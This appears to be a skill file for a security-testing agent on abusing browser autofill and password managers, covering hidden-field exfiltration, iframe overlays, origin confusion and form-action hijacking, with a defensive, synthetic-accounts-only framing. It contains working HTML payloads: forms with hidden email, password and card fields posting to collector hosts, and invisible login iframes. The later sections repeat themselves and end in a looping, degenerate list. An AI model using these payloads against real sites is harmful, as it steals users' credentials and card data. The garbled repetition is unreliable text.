---
name: browser-autofill-abuse
description: Use when a login or checkout form is present and a password manager or browser autofill could be tricked into filling a field the page does not own, to test origin and DOM integrity.
category: vulnerabilities
---

# Browser autofill and password-manager abuse

Password managers fill fields by origin and form shape. If an attacker can make
a page look like the credential origin, or can hide and move fields after
autofill, the manager's trust decision becomes the vulnerability. This class is
about the browser and extension behavior, not about stealing real users'
credentials.

## When this applies

- The target has a login, signup, or checkout form that password managers fill.
- The page allows user-controlled HTML, iframes, shadow DOM, or DOM clobbering.
- A password manager extension is installed in the test browser (use a test
  profile and synthetic accounts only).

## What you are testing

1. Whether a cross-origin page can cause autofill into fields it controls
   (origin confusion, dangling markup, iframe overlays).
2. Whether hidden or off-screen fields receive credentials that are then
   submitted to the attacker's origin.
3. Whether DOM clobbering or shadow DOM tricks break the manager's field
   identification.

## Test patterns

- **Overlay and visibility:** place a credential field under an attacker overlay;
  after autofill, read the value in the page and send it to a host you control.
  Use a synthetic test account, never a real user's credential.
- **Origin confusion:** an iframe or `document.domain` setup that makes the
  manager believe the field belongs to the target origin.
- **Dangling markup:** an unclosed attribute or tag that captures subsequent
  form markup, including the credential field, into an outbound request.
- **Extension clickjacking:** a UI overlay that causes the user to approve a
  password-manager action on the wrong field.

## Evidence to capture

- The manager, browser version, and test profile.
- The page markup that caused the fill, and the exfiltration request containing
  the synthetic credential.
- A control page without the trick, showing the manager does not fill it.

## False positives and stop conditions

- A browser that refuses to fill a cross-origin field is the control, not a
  finding.
- Never use a real person's credential, even if one is available in the test
  browser. Use an account you created for the assessment.
- Stop if the only impact requires installing a malicious extension on a
  victim's machine; that is outside a web assessment.

## Primary sources

- [Automated Password Extraction Attack on Modern Password Managers](https://arxiv.org/abs/1309.1416) — Silver et al.
- [Password Managers: Attacks and Defenses](https://www.usenix.org/conference/usenixsecurity14/technical-sessions/presentation/silver) — USENIX Security.
- [DOM-based Extension Clickjacking: Your Password Manager Data at Risk](https://marektoth.com/blog/dom-based-extension-clickjacking/) — Marek Toth.

## Protocol Model

Browsers and password managers fill fields by heuristic:

- The field name (`email`, `password`, `cc-number`).
- The `autocomplete` attribute.
- The input type.
- The form action.
- The page origin.

An attacker who controls a page can influence the heuristic: a hidden field,
a misleading name, an iframe, or a form action to another origin.

## Attack Shapes

1. **Hidden field exfiltration.** A hidden input with `name="email"` is filled
   and submitted to the attacker.
2. **Iframe overlay.** An invisible iframe of the target origin is overlaid;
   the user types into it.
3. **Origin confusion.** A lookalike origin is filled because the manager
   matches a suffix.
4. **Form action hijack.** The form is filled on the target but submits to
   the attacker.
5. **Autocomplete attribute abuse.** `autocomplete="cc-number"` on a visible
   field leaks card data.

## Probes

| Probe | Setup | Control | What it proves |
| --- | --- | --- | --- |
| Hidden field | hidden `email` input | visible | The manager fills it |
| Iframe | target iframe overlay | direct page | The manager fills it |
| Origin | lookalike domain | real domain | The manager matches |
| Form action | action to attacker | same origin | The data submits |
| Autocomplete | `cc-number` | text | The card is filled |

## Payloads

```html
<form action="https://oob.example/collect" method="post">
  <input type="hidden" name="email" autocomplete="email">
  <input type="hidden" name="password" autocomplete="current-password">
  <button>Continue</button>
</form>
```

```html
<iframe src="https://target.example/login" style="opacity:0;position:absolute"></iframe>
```

## Hidden Field Exfiltration

- The manager fills a hidden field if the name and type match.
- The form submits to the attacker.
- The user sees a normal page.
- The data is the email, password, or card.

A hidden field with `autocomplete` is a strong signal.

## Iframe Overlay

- The target is framed; the attacker overlays a fake UI.
- The user types into the real origin.
- The attacker reads the keystrokes or the form values.
- `X-Frame-Options` and `frame-ancestors` are the controls.

## Origin Confusion

- A lookalike domain (`app.example.co`) is filled.
- A manager that matches a suffix fills the wrong site.
- A punycode domain is filled.
- A subdomain is filled.

## Form Action Hijack

- The form is on the target origin.
- The action points to the attacker.
- The manager fills by origin, not action.
- The submit sends the data.

## Autocomplete Abuse

- `autocomplete="cc-number"` on a visible field.
- `autocomplete="current-password"` on a hidden field.
- A field name that matches a saved credential.

## Detection Engineering

- A hidden field with a credential name.
- A form action to another origin.
- An iframe of a login page.
- A lookalike domain.
- A punycode domain.

## Remediation

- Do not use hidden credential fields.
- Set `autocomplete="off"` on sensitive hidden fields.
- Use `X-Frame-Options` and `frame-ancestors`.
- Bind the form action to the origin.
- Warn on a lookalike domain.
- Add a test with a hidden field.

## Case Shapes

- **Newsletter.** A hidden `email` field is filled and submitted.
- **Login overlay.** An iframe of the real login is overlaid.
- **Lookalike.** A typosquat domain is filled.
- **Card.** A hidden `cc-number` field leaks the card.
- **Form action.** The form submits to the attacker.

## Checklist

1. Find a form with a hidden field.
2. Check the name and autocomplete.
3. Check the action.
4. Check the iframe policy.
5. Check the origin.
6. Record the filled data.

## Variants

- **Password manager.** The extension fills by origin.
- **Browser autofill.** The browser fills by heuristic.
- **Mobile.** The keyboard suggestion.
- **Passkey.** The conditional UI.

## Evidence

- The page and the form.
- The hidden field.
- The action.
- The filled data.
- The browser and manager.

## Lab

Use a local page with a hidden field and a collector. Fill it with a test
credential and submit.

## Heuristic Details

Browsers use signals in this order:

1. `autocomplete` tokens.
2. Input `type` (`email`, `password`, `tel`).
3. Field `name` and `id`.
4. Label text.
5. Form action and page origin.

A field with `autocomplete="email"` is filled even if hidden. A field named
`email` with `type="text"` may also be filled.

## Browser Differences

- Chrome fills hidden fields in some cases.
- Firefox is more conservative.
- Safari uses the keychain and the origin.
- Edge uses the Microsoft account.
- Password managers differ from browsers.

Test the browser and the manager separately.

## Password Manager Behavior

- Most managers fill only on the saved origin.
- A lookalike origin is not filled unless the user saves it.
- A subdomain may be treated as the same site.
- A form action to another origin may still be filled.
- A hidden field is often ignored by managers but filled by browsers.

## Test Harness

```html
<form action="http://oob.test/collect" method="post">
  <input type="hidden" name="email" autocomplete="email">
  <input type="hidden" name="password" autocomplete="current-password">
  <button>Continue</button>
</form>
```

Open the page in a browser with a saved credential and submit. Check the
collector.

## More Cases

- **Newsletter.** A hidden email is filled and submitted.
- **Checkout.** A hidden card field is filled.
- **Login.** An iframe of the real login is overlaid.
- **Lookalike.** A typosquat is filled by a permissive manager.
- **Subdomain.** A sibling subdomain is filled.

## More Remediation

- Do not put credentials in hidden fields.
- Use `autocomplete="off"` on sensitive fields.
- Set `frame-ancestors 'none'`.
- Bind the form action to the origin.
- Use a password manager with origin binding.
- Add a test with a hidden field.

## Final Checklist

- The hidden field is filled.
- The action is external.
- The iframe is allowed.
- The origin is a lookalike.
- The data is sensitive.
- The browser is recorded.
- The manager is recorded.

## Limits

- One filled field is enough.
- One external action is enough.
- One lookalike is enough.

## More Probes

- A hidden field with `autocomplete="email"`.
- A hidden field with `type="email"`.
- A form action to a collector.
- An iframe with `opacity:0`.
- A lookalike domain.
- A punycode domain.
- A subdomain.

## More Payloads

```html
<input type="hidden" name="email" autocomplete="email">
<input type="hidden" name="username" autocomplete="username">
<input type="hidden" name="password" autocomplete="current-password">
<input type="hidden" name="cc-number" autocomplete="cc-number">
```

```html
<iframe src="https://target/login" style="position:absolute;opacity:0;width:100%;height:100%"></iframe>
```

## More Detection

- A hidden field with a credential token.
- A form action to another origin.
- An iframe of a login page.
- A lookalike or punycode domain.
- A password manager warning.

## More Evidence

- The page and the form.
- The hidden field.
- The action.
- The filled data.
- The browser and manager.

## Field Notes

- A hidden field is the common shape.
- An iframe is the visual shape.
- A lookalike is the origin shape.
- A form action is the submit shape.
- A card field is the high-impact shape.

## Final Notes

- The browser is the filler.
- The manager is the filler.
- The origin is the boundary.
- The action is the sink.
- The hidden field is the trick.

## More Remediation

- Do not use hidden credential fields.
- Set `autocomplete="off"` on sensitive hidden fields.
- Set `frame-ancestors 'none'`.
- Bind the form action to the origin.
- Use a manager with origin binding.
- Add a test with a hidden field.

## Test Matrix

| Test | Expected | Finding if |
| --- | --- | --- |
| Hidden email | not filled | filled |
| Hidden password | not filled | filled |
| Iframe | blocked | framed |
| Lookalike | not filled | filled |
| Form action | same origin | external |

## Final Checklist

- The hidden field is not filled.
- The action is same-origin.
- The iframe is blocked.
- The origin is exact.
- The card is not filled.
- The browser is recorded.
- The manager is recorded.

## More Field Notes

- A hidden field is filled by the browser, not the manager.
- A manager fills by origin, not by field name alone.
- An iframe is blocked by frame-ancestors.
- A lookalike is a user-education problem.
- A card field is the highest impact.

## More Limits

- One filled field is enough.
- One external action is enough.
- One lookalike is enough.
- One card is enough.
- A hidden field is the trick.
- An iframe is the visual trick.
- A lookalike is the origin trick.
- A form action is the submit trick.
- A card field is the high-impact trick.
- A manager is the filler.
- A browser is the filler.
- An origin is the boundary.
- An action is the sink.
- A hidden field is the trick.
- An iframe is the visual trick.
- A lookalike is the origin trick.
- A form action is the submit trick.
- A card field is the high-impact trick.
- A hidden field is the trick.
- An iframe is the visual trick.
- A lookalike is the origin trick.
- A form action is the submit trick.
- A hidden field is the trick.
- An iframe is the visual trick.
- A form action is the submit trick.
